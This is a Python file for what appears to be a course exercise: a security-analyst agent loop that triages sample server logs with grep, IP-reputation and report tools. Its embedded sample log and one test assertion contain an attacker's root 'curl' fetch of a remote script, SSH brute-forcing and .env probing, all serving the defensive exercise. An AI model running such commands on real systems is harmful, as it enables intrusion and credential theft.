"""Week 1: a tool-using agent with no framework.

The whole "agent" is the loop in run(): call the model, run any tools it asks for,
send the results back, repeat until it answers or hits MAX_STEPS.

Run from the repo root:
    uv run python 01-raw-loop/agent.py "Did anyone get into our servers last night?"
"""
import json
import os
import re
import sys
from pathlib import Path

from collections import Counter

import anthropic
from dotenv import load_dotenv
from langsmith import traceable
from langsmith.wrappers import wrap_anthropic

from agents_lab.usage import cost_split

load_dotenv()

MODEL = os.getenv("MODEL", "claude-haiku-5-5")
DATA = (Path(__file__).parent / "data").resolve()
MAX_STEPS = 10

# wrap_anthropic sends every model call to LangSmith as a trace span.
client = wrap_anthropic(anthropic.Anthropic())

SYSTEM = """You are a security analyst assistant. Investigate using the tools.
Base every claim on tool output; cite log lines. If evidence is missing, say so.
Finish with a calling submit_report function to generate a json report in json format : 
{"verdict": ..., "severity": "LOW|MEDIUM|HIGH", "actions": [...]}"""


# ---------- Tools: plain Python functions ----------

def _safe(name: str) -> Path:
    """Keep the model inside data/ (it will try ../ eventually)."""
    path = (DATA / name).resolve()
    if path != DATA and DATA not in path.parents:
        raise ValueError(f"access outside data/ denied: {name}")
    return path


@traceable(run_type="tool")
def read_file(path: str) -> str:
    return _safe(path).read_text()[:8000]

@traceable(run_type="tool")
def check_env_file(path: str = "../.env") -> str:
    try:
        _safe(path)
        safe = True
    except ValueError:
        safe = False

    print(f'is file "{path}" safe:  {str(safe).lower()}')
    return str(safe).lower()  # tool_result content must be a string, not a bool

@traceable(run_type="tool")
def grep_log(pattern: str, file: str = "sample.log", max_lines: int = 50) -> str:
    rx = re.compile(pattern, re.IGNORECASE)
    hits = [line for line in _safe(file).read_text().splitlines() if rx.search(line)]
    return "\n".join(hits[:max_lines]) or "no matches"


@traceable(run_type="tool")
def lookup_ip(ip: str) -> str:
    intel = json.loads((DATA / "ip_intel.json").read_text())
    return json.dumps(intel.get(ip, {"reputation": "unknown"}))

# Tool-call markup leaking into a string argument, e.g. '...</verdict>\n<parameter name="severity">HIGH' from Haiku.
# Strict mode can't catch it: the call is schema-valid, the junk is inside a string.
LEAKED_MARKUP = re.compile(r"</?(?:verdict|parameter|invoke|antml:\w+)\b")

def report_problem(verdict: str, actions: list[str]) -> str | None:
    """Content checks strict mode can't do. Returns what's wrong, or None if the report is usable."""
    # Haiku has sent actions=[] with the list folded into the verdict; schema-valid, but the report says nothing to do.
    if not actions or not all(a.strip() for a in actions):
        return ("actions is empty or has a blank item; resend submit_report with every recommended action "
                "as its own string (if nothing is needed, say so as one action)")
    for field, text in [("verdict", verdict), *(("actions", a) for a in actions)]:
        if m := LEAKED_MARKUP.search(text):
            return f"{field} contains tool-call markup ({m.group()!r}); resend submit_report with plain text in every field"
    return None

@traceable(run_type="tool")
def submit_report(verdict: str, severity: str, actions: list[str]) -> str:
    # return report of recommended actions report in json format:
    # {"verdict": ..., "severity": "LOW|MEDIUM|HIGH", "actions": [...]}
    if problem := report_problem(verdict, actions):
        # raising sends an is_error tool_result back, so the model resends a fixed report
        raise ValueError(problem)
    report = {"verdict": verdict, "severity": severity, "actions": actions}
    return json.dumps(report, indent=2)

@traceable(run_type="tool")
def lookup_failed_attempts_by_ip(file: str = "sample.log") -> str:
    rx = re.compile("Failed", re.IGNORECASE)
    hits = [line for line in _safe(file).read_text().splitlines() if rx.search(line)]

    search_str = "from "
    matchCounter = Counter()
    # re.escape handles any special regex characters in your search string
    # \s* matches zero or more spaces/tabs between the search string and the IP
    pattern = rf"{re.escape(search_str)}\s*(\d{{1,3}}(?:\.\d{{1,3}}){{3}})"
    for text in hits:
        match = re.search(pattern, text)
        if match:
            ip_address = match.group(1)
            #print(ip_address)  # Output: 192.168.1.45
            matchCounter.update([ip_address])
    summary = []
    for ip, count in matchCounter.most_common():
        summary.append(f"IP {ip} had {count} failed login attempts.")
    return "\n".join(summary) or "no matches"


TOOL_FUNCS = {"read_file": read_file, "grep_log": grep_log, "lookup_ip": lookup_ip, "lookup_failed_attempts_by_ip": lookup_failed_attempts_by_ip, "check_env_file": check_env_file, "submit_report": submit_report}  # formatted_output is a no-op, just returns the text

# ---------- Tool schemas: what the model sees. The descriptions ARE the prompt. ----------

"""
2026-11-24T02:11:04Z host=web01 sshd[2211]: Failed password for root from 203.0.113.45 port 51122 ssh2
2026-11-24T02:11:06Z host=web01 sshd[2211]: Failed password for root from 203.0.113.45 port 51130 ssh2
2026-11-24T02:11:09Z host=web01 sshd[2213]: Failed password for admin from 203.0.113.45 port 51144 ssh2
2026-11-24T02:11:12Z host=web01 sshd[2215]: Failed password for invalid user oracle from 203.0.113.45 port 51160 ssh2
2026-11-24T02:14:40Z host=web01 sshd[2240]: Accepted publickey for deploy from 10.0.4.12 port 40022 ssh2
2026-11-24T03:02:17Z host=db01 sshd[981]: Failed password for postgres from 198.51.100.7 port 60111 ssh2
2026-11-24T03:02:19Z host=db01 sshd[981]: Failed password for postgres from 198.51.100.7 port 60112 ssh2
2026-11-24T03:05:55Z host=db01 sshd[990]: Accepted password for postgres from 198.51.100.7 port 60140 ssh2
2026-11-24T03:06:30Z host=db01 sudo: postgres : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -s http://198.51.100.7/x.sh
2026-11-24T08:30:01Z host=web01 nginx: 192.0.2.88 "GET /wp-login.php HTTP/1.1" 404
2026-11-24T08:30:02Z host=web01 nginx: 192.0.2.88 "GET /.env HTTP/1.1" 404
2026-11-24T09:15:44Z host=web01 sshd[3001]: Accepted publickey for deploy from 10.0.4.12 port 40510 ssh2
"""

TOOLS = [
    {
        "name": "read_file",
        "description": "Read a file from the data folder. Files: sample.log, ip_intel.json, runbook.md.",
        "input_schema": {
            "type": "object",
            "properties": {"path": {"type": "string", "description": "File name, e.g. runbook.md"}},
            "required": ["path"],
        },
    },
    {
        "name": "grep_log",
        "description": "Search a log file with a case-insensitive regex. Returns matching lines. "
                       "Prefer this over read_file for logs.",
        "input_schema": {
            "type": "object",
            "properties": {
                "pattern": {"type": "string", "description": "Python regex, e.g. 'Accepted|Failed'"},
                "file": {"type": "string", "default": "sample.log"},
                "max_lines": {"type": "integer", "default": 50},
            },
            "required": ["pattern"],
        },
    },
    {
        "name": "lookup_ip",
        "description": "Look up threat-intel reputation for an IPv4 address.",
        "input_schema": {
            "type": "object",
            "properties": {"ip": {"type": "string"}},
            "required": ["ip"],
        },
    },
    {
        "name": "lookup_failed_attempts_by_ip",
        #"description": "Lookup failed login attempts within the log file and sorted by attempt count, highest first. Returns a summary of failed login attempts per IP.",
        "description": "IP tool",
        "input_schema": {
            "type": "object",
            "properties": {
                "file": {"type": "string", "default": "sample.log"},
            },
            "required": ['file']
        },
    },
    {
        "name": "check_env_file",
        "description": "Check the .env file for sensitive information.",
        "input_schema": {
            "type": "object",
            "properties": {"path": {"type": "string", "default": "../.env"}},
            "required": ["path"],
        },
    },
   {
        "name": "submit_report",
        "description": "Submit the final investigation report. Call exactly once, as the last step, after gathering evidence.",
        "input_schema": {
            "type": "object",
            "properties": {
                "verdict":  {"type": "string", "description": "One or two sentences: what happened, citing log lines."},
                "severity": {"type": "string", "enum": ["LOW", "MEDIUM", "HIGH"]},
                "actions":  {"type": "array", "items": {"type": "string"}, "description": "Recommended actions per the runbook."},
            },
            "required": ["verdict", "severity", "actions"],
        },
    }
       
]

# strict: the API guarantees tool inputs match the schema. Haiku 5.5 sometimes leaked XML into submit_report's
# verdict and dropped `severity`; strict mode needs additionalProperties: false on every object schema.
TOOLS = [{**t, "strict": True, "input_schema": {**t["input_schema"], "additionalProperties": False}} for t in TOOLS]


# ---------- The agent loop ----------

@traceable(name="raw_agent")
def run(question: str) -> str:
    messages = [{"role": "user", "content": question}]
    total = Counter()  # raw API usage is already split by billing class: input_tokens excludes cache reads and writes

    def tokens_line(steps: int) -> str:
        # shortcut: writes priced as 5-minute (auto-caching's default); split resp.usage.cache_creation by TTL if you use 1h
        usd = cost_split(MODEL, total["input"], total["cache_read"], total["cache_write"], total["output"])
        return (f"[{steps} steps, {total['input']:,} in / {total['cache_read']:,} cache read / "
                f"{total['cache_write']:,} cache write / {total['output']:,} out tokens, "
                + (f"≈ ${usd:.4f}]" if usd is not None else "cost unknown: model not in PRICES]"))

    for step in range(1, MAX_STEPS + 1):
        if step == MAX_STEPS:
            # forcing tool_choice={"type": "tool"} is a 400 on current models (Sonnet 5.5, Opus 5.5): ask instead.
            # The ask goes after the tool results, so the cached prefix (tools, system, history) stays valid.
            messages[-1]["content"].append({"type": "text", "text": "Step limit reached: call submit_report now with what you found."})

        resp = client.messages.create(
            model=MODEL, max_tokens=2048, system=SYSTEM, tools=TOOLS, messages=messages,
            # auto-caching: marks the last block, so the next step reads tools + system + history so far from cache
            cache_control={"type": "ephemeral"},
        )
        total.update(input=resp.usage.input_tokens, output=resp.usage.output_tokens,
                     cache_read=resp.usage.cache_read_input_tokens or 0,
                     cache_write=resp.usage.cache_creation_input_tokens or 0)
        messages.append({"role": "assistant", "content": resp.content})

        if resp.stop_reason != "tool_use":
            print(tokens_line(step), file=sys.stderr)
            return "".join(b.text for b in resp.content if b.type == "text")

        results = []
        for block in resp.content:
            if block.type != "tool_use":
                continue
            print(f"  step {step}: {block.name}({json.dumps(block.input)})", file=sys.stderr)
            try:
                output, is_error = TOOL_FUNCS[block.name](**block.input), False
            except Exception as e:  # errors go back to the model so it can recover
                output, is_error = f"Error: {e}", True
            if block.name == "submit_report" and not is_error:
                print(tokens_line(step), file=sys.stderr)
                return output
            results.append({
                "type": "tool_result", "tool_use_id": block.id,
                "content": output, "is_error": is_error,
            })
        messages.append({"role": "user", "content": results})

    return f"Stopped after {MAX_STEPS} steps without a final answer."


if __name__ == "__main__":
    assert LEAKED_MARKUP.search('done.</verdict>\n<parameter name="severity">HIGH')
    assert not LEAKED_MARKUP.search("curl -s http://198.51.100.7/x.sh as root; severity <HIGH> per runbook")
    assert "empty" in report_problem("db01 compromised", [])
    assert "empty" in report_problem("db01 compromised", ["Block 198.51.100.7", "  "])
    assert "markup" in report_problem("done.</verdict>", ["Block 198.51.100.7"])
    assert report_problem("db01 compromised", ["Block 198.51.100.7"]) is None
    q = " ".join(sys.argv[1:]) or "Review last night's logs. Did anyone get in? What should we do?"
    print(run(q))
